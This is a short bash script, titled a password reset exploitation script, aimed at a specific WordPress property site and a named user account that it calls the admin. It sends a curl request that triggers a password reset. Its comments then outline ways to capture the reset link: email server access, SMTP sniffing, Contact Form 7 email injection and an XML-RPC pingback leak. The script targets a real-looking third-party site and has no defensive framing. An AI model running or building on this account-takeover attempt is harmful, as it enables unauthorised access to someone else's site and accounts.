#!/bin/bash
# Password reset exploitation script

# 1. Trigger password reset for admin
curl -X POST https://www.tysons.co.ke/properties/wp-login.php?action=lostpassword \
  -d "user_login=esanya" \
  -d "redirect_to=https://www.tysons.co.ke/properties/wp-admin/" \
  -d "wp-submit=Get New Password" \
  -v

# 2. Check for reset link in response (might be in email)
# Note: You'd need access to the email server or sniff SMTP

# 3. Alternative: Try to intercept reset link via:
# - Email injection via Contact Form 7
# - XML-RPC pingback to leak reset link
